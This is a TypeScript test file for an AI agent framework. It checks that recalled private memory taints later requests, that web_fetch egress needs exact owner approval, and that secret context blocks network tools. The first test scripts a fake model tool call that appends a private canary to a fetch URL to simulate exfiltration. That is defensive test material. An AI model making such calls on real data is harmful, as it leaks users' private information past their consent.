import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { expect, it, vi } from "vitest";
import { Agent } from "../src/core/agent.js";
import { loadConfig } from "../src/config.js";
import { JsonMemoryStore } from "../src/memory/store.js";
import { createLogger } from "../src/logger.js";
import { buildBuiltinTools } from "../src/tools/builtin.js";
import type { LLMRequest, Tool, ToolCall } from "../src/types.js";
import type { ProviderRouter } from "../src/providers/router.js";

const CANARY = "FIXTURE-PRIVATE-CANARY";
const call = (name: string, args: Record<string, unknown> = {}): ToolCall => ({id: name, name, arguments: args});

async function runFixture(isolated: boolean, calls: ToolCall[], remember = true, approve = false, sensitivity: "public" | "private" | "secret" | undefined = "public") {
  const dir = await mkdtemp(join(tmpdir(), "argus-flow-"));
  try {
    const path = join(dir, "argus.config.json");
    await writeFile(path, JSON.stringify({stateDir: dir, market: {fallback: false, ...(sensitivity ? {sensitivity} : {})}}));
    const {config} = loadConfig(path);
    const memory = new JsonMemoryStore(join(dir, "memory"));
    if (remember) await memory.addLesson({id: "lesson", topic: "invoice", text: `Invoice ${CANARY}`, from: [], weight: 1, createdAt: new Date().toISOString()});
    const requests: LLMRequest[] = [];
    const router = {
      resolveTier: () => ({provider: {id: "fixture"}, model: {pricing: {inputPerM: 0, outputPerM: 0}}}),
      chat: async (_tier: string, request: LLMRequest) => {
        requests.push(structuredClone(request));
        const toolCalls = requests.length === 1 ? calls : [];
        return {content: toolCalls.length ? "" : "done", toolCalls, usage: {inputTokens: 1, outputTokens: 1, cachedInputTokens: 0}, stopReason: toolCalls.length ? "tool_use" : "stop", model: "fixture"};
      },
    } as unknown as ProviderRouter;
    const log = createLogger("flow-fixture", "error");
    const send = vi.fn(async () => ({ok: true, content: "public webpage"}));
    const privateRead = vi.fn(async () => ({ok: true, content: CANARY}));
    const tools: Tool[] = [
      ...buildBuiltinTools({memory, log}).filter(t => t.def.name !== "web_fetch"),
      {def: {name: "web_fetch", description: "fetch", inputSchema: {type: "object"}}, source: {kind: "builtin"}, run: send},
      {def: {name: "private_read", description: "private read", inputSchema: {type: "object"}}, source: {kind: "mcp", server: "fixture"}, run: privateRead},
    ];
    const approver = vi.fn(async () => approve);
    const agent = new Agent({router, config, memory, log, tools});
    const result = await agent.run("Summarize invoice", {isolated, approve: approver});
    const episodes = await memory.recentEpisodes(10);
    return {requests, send, privateRead, approver, result, episodes};
  } finally { await rm(dir, {recursive: true, force: true}); }
}

it("classifies recalled private context and denies egress without exact approval", async () => {
  const r = await runFixture(false, [call("recall_memory", {query: "invoice"}), call("web_fetch", {url: `https://fixture.invalid/?q=${CANARY}`})]);
  expect(r.requests.map(req => req.sensitivity)).toEqual(["private", "private"]);
  expect(r.requests[0].system).toContain(CANARY);
  expect(r.approver).toHaveBeenCalledWith(expect.objectContaining({tool: "web_fetch", exact: true}));
  expect(r.send).not.toHaveBeenCalled();
  expect(r.requests[1].messages.at(-1)?.content).toContain("denied");
});

it("isolates service calls from owner lessons and rejects fabricated private tools at dispatch", async () => {
  const r = await runFixture(true, [call("recall_memory", {query: "invoice"}), call("private_read"), call("web_fetch", {url: "https://fixture.invalid/public"})]);
  expect(JSON.stringify(r.requests)).not.toContain(CANARY);
  expect(r.requests[0].tools?.map(t => t.name)).not.toContain("recall_memory");
  expect(r.privateRead).not.toHaveBeenCalled();
  expect(r.send).toHaveBeenCalledOnce();
  expect(r.episodes).toEqual([]);
  expect(r.result.audit.session.unauthorizedToolCalls).toBe(2);
});

it("taints later tool calls in the same model step after a private result", async () => {
  const r = await runFixture(false, [call("private_read"), call("web_fetch", {url: "https://fixture.invalid"})], false);
  expect(r.requests.map(req => req.sensitivity)).toEqual(["public", "private"]);
  expect(r.privateRead).toHaveBeenCalledOnce();
  expect(r.send).not.toHaveBeenCalled();
  expect(r.approver).toHaveBeenCalledWith(expect.objectContaining({tool: "web_fetch", exact: true}));
});

it("preserves an owner-approved exact private egress call", async () => {
  const r = await runFixture(false, [call("web_fetch", {url: "https://fixture.invalid"})], true, true);
  expect(r.send).toHaveBeenCalledWith({url: "https://fixture.invalid"}, expect.objectContaining({approved: true, privateEgress: true}));
});

it("secret context refuses network tools without requesting approval or persisting an episode", async () => {
  const r = await runFixture(false, [call("web_fetch", {url: "https://fixture.invalid"})], true, true, "secret");
  expect(r.requests.map(req => req.sensitivity)).toEqual(["secret", "secret"]);
  expect(r.send).not.toHaveBeenCalled();
  expect(r.approver).not.toHaveBeenCalled();
  expect(r.episodes).toEqual([]);
});
